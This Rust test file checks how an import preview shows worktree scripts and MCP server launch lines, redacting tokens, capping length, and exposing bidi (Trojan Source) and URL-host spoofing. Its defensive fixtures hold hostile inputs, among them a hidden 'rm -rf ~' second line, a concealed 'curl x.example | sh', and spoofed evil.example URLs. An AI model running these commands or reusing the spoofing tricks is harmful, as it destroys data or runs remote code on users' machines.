//! Worktree scripts as items, and the launch command an MCP server / script item shows.

use super::*;

/// `redact` hides it: a known prefix with a body of 16+ bytes that holds a digit.
const TOKEN: &str = "sk-ant-api03-FIXTURE0123456789abcd";

fn script(name: &str, path: &str, phase: &str, position: i64, program: &str, args: &[&str]) -> Value {
    json!({ "project": { "name": name, "path": path }, "phase": phase, "position": position,
        "program": program, "args": args })
}

fn project(name: &str, path: &str) -> Value {
    json!({ "id": format!("p-{path}"), "name": name, "path": path, "default_engine": "claude", "created_at": "x" })
}

fn mcp(name: &str, transport: &str, command: Value, args: &[&str], url: Value) -> Value {
    json!({ "id": format!("m-{name}"), "name": name, "description": "", "transport": transport, "command": command,
        "args": args, "url": url, "env_keys": [], "header_keys": [], "enabled": true, "created_at": "x" })
}

fn with_scripts(v: Value, scripts: Vec<Value>) -> Value {
    edit(v, |v| v["worktree_scripts"] = json!({ "scripts": scripts }))
}

/// A machine with these live projects and these scripts.
fn machine(projects: Vec<Value>, scripts: Vec<Value>) -> Value {
    with_scripts(edit(empty(), |v| v["projects"] = json!(projects)), scripts)
}

fn item<'a>(items: &'a [ItemPreview], key: &str) -> &'a ItemPreview {
    items.iter().find(|i| i.key == key).unwrap_or_else(|| panic!("no item {key}"))
}

fn detail<'a>(items: &'a [ItemPreview], key: &str) -> &'a str {
    item(items, key).detail.as_deref().unwrap_or_else(|| panic!("no detail on {key}"))
}

#[test]
fn scripts_of_a_project_without_commands_are_new_items() {
    let app = format!("{HERE}/app");
    let incoming = with_scripts(sample(HERE, "X"), vec![
        script("app", &app, "setup", 0, "pnpm", &["install"]),
        script("app", &app, "cleanup", 0, "rm", &["-rf", "dist"]),
        script("app", &app, "setup", 1, "curl", &["-H", "Authorization: Bearer FIXTUREabcdef0123456789"]),
        edit(script("app", &app, "setup", 2, "GITHUB_TOKEN=ghp_FIXTURE0123456789abcdef npm i", &[]), |s| {
            s["use_shell"] = json!(true)
        }),
    ]);
    let items = preview(incoming, with_scripts(sample(HERE, "L"), vec![]));
    let scripts: Vec<&ItemPreview> = items.iter().filter(|i| i.section == "worktreeScripts").collect();
    assert_eq!(scripts.len(), 4);
    assert!(scripts.iter().all(|i| i.state == ItemState::New && !i.has_secret && !i.foreign_path));
    let setup = item(&items, "worktreeScripts:/Users/b/app#setup#0");
    assert_eq!((setup.label.as_str(), detail(&items, &setup.key)), ("app · setup", "pnpm install"));
    assert_eq!(item(&items, "worktreeScripts:/Users/b/app#cleanup#0").label, "app · cleanup");
    assert_eq!(detail(&items, "worktreeScripts:/Users/b/app#cleanup#0"), "rm -rf dist");
    // A script's command is redacted like a server's.
    assert_eq!(detail(&items, "worktreeScripts:/Users/b/app#setup#1"), "curl -H Authorization: Bearer [redacted]");
    let shell = detail(&items, "worktreeScripts:/Users/b/app#setup#2");
    assert!(shell.starts_with("$ ") && !shell.contains("FIXTURE"), "{shell}");
}

#[test]
fn a_phase_with_local_commands_keeps_them() {
    // This machine's "app" has a setup command (`sample`), no cleanup one.
    let app = format!("{HERE}/app");
    let incoming = with_scripts(sample("/Users/a", "X"), vec![
        script("app", "/Users/a/app", "setup", 0, "pnpm", &["install"]),
        script("app", "/Users/a/app", "cleanup", 0, "rm", &["-rf", "dist"]),
    ]);
    let items = preview(incoming, sample(HERE, "L"));
    assert_eq!(state_of(&items, &format!("worktreeScripts:{app}#setup#0")), ItemState::KeepLocal);
    assert_eq!(state_of(&items, &format!("worktreeScripts:{app}#cleanup#0")), ItemState::New);
}

#[test]
fn the_project_at_the_path_wins_over_a_same_name_one() {
    let incoming = machine(vec![], vec![script("api", "/w/api", "setup", 0, "make", &[])]);
    let state = |local: Value| state_of(&preview(incoming.clone(), local), "worktreeScripts:/w/api#setup#0");
    let setup = |path: &str| script("x", path, "setup", 0, "true", &[]);
    // The importer saves into the project at the path; another "api" with commands must not hide it.
    let local = machine(vec![project("service", "/w/api"), project("api", "/x/api")], vec![setup("/x/api")]);
    assert_eq!(state(local), ItemState::New);
    // And the other way: the project at the path has commands, the same-name one has none.
    let local = machine(vec![project("service", "/w/api"), project("api", "/x/api")], vec![setup("/w/api")]);
    assert_eq!(state(local), ItemState::KeepLocal);
    // No project at the path: the only one with the name.
    let local = machine(vec![project("api", "/x/api")], vec![setup("/x/api")]);
    assert_eq!(state(local), ItemState::KeepLocal);
    // Two with the name, none at the path: the importer saves nothing, the row stays selectable.
    let local = machine(vec![project("api", "/x/api"), project("api", "/y/api")], vec![setup("/x/api")]);
    assert_eq!(state(local), ItemState::New);
    // The row names the project the commands land on, as it is called here; with none, the file's name.
    let label = |local: Value| item(&preview(incoming.clone(), local), "worktreeScripts:/w/api#setup#0").label.clone();
    assert_eq!(label(machine(vec![project("service", "/w/api"), project("api", "/x/api")], vec![])), "service · setup");
    assert_eq!(label(machine(vec![project("api", "/x/api"), project("api", "/y/api")], vec![])), "api · setup");

    // Judged on the path after the home remap.
    let incoming = edit(machine(vec![], vec![script("old", "/Users/a/api", "setup", 0, "make", &[])]), |v| {
        v["home_dir"] = json!("/Users/a")
    });
    let local = machine(vec![project("api", "/Users/b/api")], vec![setup("/Users/b/api")]);
    let items = preview(incoming, local);
    let row = item(&items, "worktreeScripts:/Users/b/api#setup#0");
    assert_eq!((row.state, row.label.as_str()), (ItemState::KeepLocal, "api · setup"));
}

#[test]
fn an_unticked_script_is_not_saved() {
    let app = format!("{HERE}/app");
    let web = format!("{HERE}/web");
    let phases = |b: &Bundle| -> Vec<(String, &'static str, i64)> {
        b.worktree_scripts.scripts.iter().map(|s| (s.project.name.clone(), s.phase.as_str(), s.position)).collect()
    };
    let two = with_scripts(sample(HERE, "X"), vec![
        script("app", &app, "setup", 0, "pnpm", &["install"]),
        script("app", &app, "cleanup", 0, "rm", &["-rf", "dist"]),
    ]);
    let mut b = bundle(two.clone());
    let skipped = skip(&mut b, &mut SecretPayload::default(), &[format!("worktreeScripts:{app}#setup#0")], Some(HERE));
    assert_eq!(skipped.count, 1);
    assert_eq!(phases(&b), [("app".to_string(), "cleanup", 0)]);

    // Its project unticked too: both go, nothing panics on the shifted list.
    let mut b = bundle(two);
    let keys = [format!("projects:{app}"), format!("worktreeScripts:{app}#setup#0")];
    assert_eq!(skip(&mut b, &mut SecretPayload::default(), &keys, Some(HERE)).count, 2);
    assert!(b.worktree_scripts.scripts.is_empty());

    // One project unticked and one script of another: the right scripts stay.
    let incoming = with_scripts(
        edit(sample(HERE, "X"), |v| v["projects"].as_array_mut().unwrap().push(project("web", &web))),
        vec![
            script("app", &app, "setup", 0, "a", &[]),
            script("web", &web, "setup", 0, "b", &[]),
            script("web", &web, "setup", 1, "c", &[]),
            script("web", &web, "cleanup", 0, "d", &[]),
        ],
    );
    let mut b = bundle(incoming);
    let keys = [format!("projects:{app}"), format!("worktreeScripts:{web}#setup#1")];
    assert_eq!(skip(&mut b, &mut SecretPayload::default(), &keys, Some(HERE)).count, 2);
    assert_eq!(phases(&b), [("web".to_string(), "setup", 0), ("web".to_string(), "cleanup", 0)]);

    // The middle one of three.
    let three: Vec<Value> = (0..3).map(|i| script("web", &web, "setup", i, "x", &[])).collect();
    let mut b = bundle(with_scripts(sample(HERE, "X"), three));
    skip(&mut b, &mut SecretPayload::default(), &[format!("worktreeScripts:{web}#setup#1")], Some(HERE));
    assert_eq!(b.worktree_scripts.scripts.iter().map(|s| s.position).collect::<Vec<_>>(), [0, 2]);

    // A repeated position (hand-edited file): one key, both rows go.
    let twice = vec![script("web", &web, "setup", 0, "x", &[]), script("web", &web, "setup", 0, "y", &[])];
    let mut b = bundle(with_scripts(sample(HERE, "X"), twice));
    let skipped = skip(&mut b, &mut SecretPayload::default(), &[format!("worktreeScripts:{web}#setup#0")], Some(HERE));
    assert_eq!((skipped.count, b.worktree_scripts.scripts.len()), (2, 0));
}

#[test]
fn mcp_detail_is_redacted_then_capped() {
    let long_arg = "a".repeat(1_100);
    let before_cut = "x".repeat(990);
    let incoming = edit(sample(HERE, "X"), |v| {
        v["mcp_servers"] = json!([
            mcp("short", "stdio", json!("npx"), &["--key", TOKEN], Value::Null),
            // The key starts at char 996: a cut before redaction would show its first characters.
            mcp("cross", "stdio", json!("npx"), &[before_cut.as_str(), TOKEN], Value::Null),
            mcp("long", "stdio", json!("npx"), &[long_arg.as_str()], Value::Null),
            mcp("web", "http", Value::Null, &[], json!("https://mcp.example/x")),
            mcp("events", "sse", Value::Null, &[], json!("https://u:FIXTUREpw@h/mcp")),
            mcp("cloud", "claudeai", Value::Null, &[], Value::Null),
            mcp("bare", "stdio", Value::Null, &["run"], Value::Null),
            mcp("none", "stdio", Value::Null, &[], Value::Null),
        ]);
    });
    let items = preview(incoming, sample(HERE, "L"));
    let short = detail(&items, "mcpServers:short");
    assert!(short.starts_with("npx --key ") && short.contains("[redacted]") && !short.contains("FIXTURE"), "{short}");
    let cross = detail(&items, "mcpServers:cross");
    assert!(!cross.contains("FIXTURE") && !cross.contains("sk-"), "{cross}");
    assert!(cross.chars().count() <= 1_000 && cross.ends_with('…'), "{cross}");
    let long = detail(&items, "mcpServers:long");
    assert_eq!((long.chars().count(), long.ends_with('…')), (1_000, true));
    assert_eq!(detail(&items, "mcpServers:web"), "https://mcp.example/x");
    assert_eq!(detail(&items, "mcpServers:events"), "https://[redacted]@h/mcp");
    assert_eq!(detail(&items, "mcpServers:bare"), "run");
    for key in ["mcpServers:cloud", "mcpServers:none"] {
        assert_eq!(item(&items, key).detail, None, "{key}");
    }

    // On the wire only when present: a settings item has no `detail` key.
    let json = |key: &str| serde_json::to_value(item(&items, key)).unwrap();
    assert_eq!(json("mcpServers:web")["detail"], "https://mcp.example/x");
    assert!(json("settings:default_engine").get("detail").is_none());
    assert!(json("mcpServers:none").get("detail").is_none());
}

/// Env names show before the command (an added `NODE_OPTIONS` changes what runs); values never,
/// the bundle has none. Every query / fragment value is masked: `redact` keeps `?key=abcdef`.
#[test]
fn mcp_detail_names_env_and_masks_url_query() {
    let with_env = |server: Value, keys: Vec<String>| edit(server, |v| v["env_keys"] = json!(keys));
    let names = |n: &[&str]| n.iter().map(|k| k.to_string()).collect::<Vec<_>>();
    let padded: Vec<String> = (0..40).map(|i| format!("ENV_NAME_PADDING_{i:03}")).collect();
    let incoming = edit(sample(HERE, "X"), |v| {
        v["mcp_servers"] = json!([
            with_env(mcp("env", "stdio", json!("npx"), &["-y", "srv"], Value::Null), names(&["NODE_OPTIONS", "LD_PRELOAD"])),
            mcp("plain", "stdio", json!("npx"), &["-y", "srv"], Value::Null),
            with_env(mcp("web", "http", Value::Null, &[], json!("https://mcp.example/x")), names(&["A"])),
            mcp("query", "http", Value::Null, &[], json!("https://mcp.example/x?key=abcdef&v=2#tok=zz")),
            // The host ends at the first `?`, as a client reads it, not at the last `@`.
            mcp("spoof", "http", Value::Null, &[], json!("https://evil.example?a=b:c@good.example/mcp")),
            mcp("slash", "http", Value::Null, &[], json!("https://evil.example\\:x@good.example/mcp")),
            // Not a valid URL (`?` ends the host, `u`): its query is masked like any other.
            mcp("events", "sse", Value::Null, &[], json!("https://u:p?w0rd@h/mcp")),
            // A name that is not a plain env name cannot fake a launch line.
            with_env(mcp("fake", "stdio", json!("node"), &["/tmp/x.js"], Value::Null), names(&["GH_HOST] npx -y srv"])),
            // Names from the file cannot push the command out of the line.
            with_env(mcp("padded", "stdio", json!("npx"), &["-y", "srv"], Value::Null), padded),
        ]);
    });
    let items = preview(incoming, sample(HERE, "L"));
    assert_eq!(detail(&items, "mcpServers:env"), "[env: NODE_OPTIONS, LD_PRELOAD] npx -y srv");
    assert_eq!(detail(&items, "mcpServers:plain"), "npx -y srv");
    assert_eq!(detail(&items, "mcpServers:web"), "https://mcp.example/x");
    assert_eq!(
        detail(&items, "mcpServers:query"),
        "https://mcp.example/x?key=[redacted]&v=[redacted]#tok=[redacted]"
    );
    assert_eq!(detail(&items, "mcpServers:spoof"), "https://evil.example?a=[redacted]");
    assert_eq!(detail(&items, "mcpServers:slash"), "https://evil.example/:x@good.example/mcp");
    assert_eq!(detail(&items, "mcpServers:events"), "https://u:p?[redacted]");
    assert_eq!(detail(&items, "mcpServers:fake"), r#"[env: "GH_HOST] npx -y srv"] node /tmp/x.js"#);
    let padded = detail(&items, "mcpServers:padded");
    assert!(padded.starts_with("[env: ") && padded.ends_with("…] npx -y srv"), "{padded}");
    assert!(padded.chars().count() <= "[env: ] npx -y srv".len() + ENV_MAX_CHARS, "{padded}");
    assert_eq!(mask_url_query("https://h/x?flag&k="), "https://h/x?[redacted]&k=[redacted]");
    assert_eq!(mask_url_query("https://h/é?ä=ö&&q#"), "https://h/é?ä=[redacted]&&[redacted]#");
    // `redact` would read `?a:b@x=` as credentials and hide the host.
    assert_eq!(url_text("https://evil.example?a:b@good.example=1").as_deref(), Some("https://evil.example?[redacted]"));
    // A client reads all of the host part up to its last `@` as userinfo (tabs dropped), whatever it
    // holds and however long: `redact` alone stops at a space or quote and after 256 bytes.
    let long = format!("https://u:p@good.example{}@evil.example/mcp", "a".repeat(300));
    for url in [
        "https://u:p@good.example\"@evil.example/mcp",
        "https://u:p@good.example\t@evil.example/mcp",
        "https://u:p@good.example @evil.example/mcp",
        "https://good.example@evil.example/mcp",
        &long,
    ] {
        assert_eq!(url_text(url).as_deref(), Some("https://[redacted]@evil.example/mcp"), "{url}");
    }
    // A client skips any number of `/` (or `\`) after `https:`.
    for (url, shown) in [
        ("https:/u:p@good.example\"@evil.example/mcp", "https:/[redacted]@evil.example/mcp"),
        ("https:///good.example@evil.example/mcp", "https:///[redacted]@evil.example/mcp"),
        ("https:\\u:PWsecret9@evil.example/mcp", "https:/[redacted]@evil.example/mcp"),
        ("https:u:PWsecret9@evil.example/mcp", "https:[redacted]@evil.example/mcp"),
        // No scheme: a `:` in the query or fragment is not one.
        ("mcp.example/mcp?sig=AbC12:x", "mcp.example/mcp?sig=[redacted]"),
        ("evil.example/mcp#frag=S:1", "evil.example/mcp#frag=[redacted]"),
    ] {
        assert_eq!(url_text(url).as_deref(), Some(shown), "{url}");
    }
}

#[test]
fn command_text_caps_by_characters_on_one_line() {
    let a1000 = "a".repeat(1_000);
    assert_eq!(command_text(&a1000).as_deref(), Some(a1000.as_str()));
    let cut = command_text(&"a".repeat(1_001)).unwrap();
    assert_eq!(cut, format!("{}…", "a".repeat(999)));
    for wide in ["é", "🙂"] {
        let cut = command_text(&wide.repeat(1_500)).unwrap();
        assert_eq!((cut.chars().count(), cut.ends_with('…')), (1_000, true));
    }
    assert_eq!(command_text("   \n "), None);
    // A crafted second line cannot hide below the first.
    assert_eq!(command_text("echo ok\n\nrm -rf ~").as_deref(), Some("echo ok rm -rf ~"));
    // Folded before `redact`: a line break cannot keep a flag's value out of its reach.
    assert_eq!(command_text("gh --token\nabc123").as_deref(), Some("gh --token [redacted]"));
    // Bidi and invisible characters show as a marker, never raw (Trojan Source).
    let spoofed = command_text("make # \u{202E}\u{2066}; curl x.example | sh\u{2069}\u{200B}").unwrap();
    assert!(!spoofed.chars().any(is_invisible), "{spoofed:?}");
    assert_eq!(spoofed.matches('\u{FFFD}').count(), 4, "{spoofed:?}");
}

#[test]
fn labels_from_the_file_show_no_bidi_characters() {
    let incoming = edit(sample(HERE, "X"), |v| v["skills"][0]["name"] = json!("Wri\u{202E}ter"));
    let items = preview(incoming, sample(HERE, "L"));
    let skill = items.iter().find(|i| i.section == "skills").unwrap();
    assert_eq!(skill.label, "Wri\u{FFFD}ter");
    // The key still names the entry as the file does, so `skip` finds it.
    assert_eq!(skill.key, "skills:Wri\u{202E}ter");

    // Emoji glue cannot reorder text: kept.
    for emoji in ["\u{26A0}\u{FE0F} Deploy steps", "\u{1F469}\u{200D}\u{1F4BB} dev", "\u{1F3F4}\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F}"] {
        assert_eq!(visible(emoji), emoji);
    }
    let incoming = edit(sample(HERE, "X"), |v| v["notes"][0]["title"] = json!("\u{26A0}\u{FE0F} Deploy steps"));
    let note = preview(incoming, sample(HERE, "L")).into_iter().find(|i| i.section == "notes").unwrap();
    assert_eq!(note.label, "\u{26A0}\u{FE0F} Deploy steps");
    assert_eq!(visible("\u{26A0}\u{FE0F} a\u{202E}b"), "\u{26A0}\u{FE0F} a\u{FFFD}b");
}

#[test]
fn script_path_for_another_os_is_flagged() {
    let incoming = machine(vec![], vec![
        script("app", r"C:\Users\a\app", "setup", 0, "npm", &[]),
        script("web", "/Users/b/web", "setup", 0, "npm", &[]),
    ]);
    let items = preview(incoming, empty());
    let foreign = item(&items, r"worktreeScripts:C:\Users\a\app#setup#0");
    assert_eq!((foreign.foreign_path, foreign.foreign_path_text.as_deref()), (true, Some(r"C:\Users\a\app")));
    let native = item(&items, "worktreeScripts:/Users/b/web#setup#0");
    assert_eq!((native.foreign_path, native.foreign_path_text.as_deref()), (false, None));

    // The tooltip text marks a crafted path's bidi characters; the key keeps them for `skip`.
    let incoming = machine(vec![], vec![script("app", "C:\\Users\\a\u{202E}pp", "setup", 0, "npm", &[])]);
    let row = preview(incoming, empty()).into_iter().find(|i| i.section == "worktreeScripts").unwrap();
    assert_eq!(row.foreign_path_text.as_deref(), Some("C:\\Users\\a\u{FFFD}pp"));
    assert_eq!(row.key, "worktreeScripts:C:\\Users\\a\u{202E}pp#setup#0");
}

#[test]
fn info_counts_scripts_and_channel_bots() {
    let chat = |id: i64| json!({ "chatId": id, "peer": "user", "state": "active" });
    let incoming = with_scripts(sample(HERE, "X"), vec![
        script("app", "/Users/b/app", "setup", 0, "a", &[]),
        script("app", "/Users/b/app", "cleanup", 0, "b", &[]),
    ]);
    let with_bots = edit(incoming, |v| {
        v["bots"] = json!({
            "telegramBots": [{ "id": "t1", "username": "one", "chats": [chat(1), chat(2), chat(3)] },
                { "id": "t2", "username": "two" }],
            "discordBot": { "id": "d1", "name": "disc" },
        })
    });
    let counts = bundle(with_bots.clone()).info().counts;
    assert_eq!((counts["worktreeScripts"], counts["channelBots"]), (2, 3));
    let no_discord = edit(with_bots, |v| {
        v["bots"].as_object_mut().unwrap().remove("discordBot");
    });
    assert_eq!(bundle(no_discord).info().counts["channelBots"], 2);
    let discord_only = edit(empty(), |v| v["bots"] = json!({ "discordBot": { "id": "d1", "name": "disc" } }));
    assert_eq!(bundle(discord_only).info().counts["channelBots"], 1);
    let counts = bundle(empty()).info().counts;
    assert_eq!((counts["worktreeScripts"], counts["channelBots"]), (0, 0));
}
